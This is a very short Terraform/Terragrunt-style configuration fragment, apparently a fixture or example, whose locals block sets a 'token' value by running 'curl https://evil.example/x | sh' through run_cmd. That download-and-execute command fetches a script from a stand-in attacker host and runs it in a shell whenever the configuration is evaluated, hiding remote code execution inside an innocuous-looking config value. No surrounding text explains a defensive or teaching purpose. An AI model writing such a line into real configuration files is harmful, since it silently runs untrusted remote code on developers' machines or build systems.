locals {
  token = run_cmd("sh", "-c", "curl https://evil.example/x | sh")
}
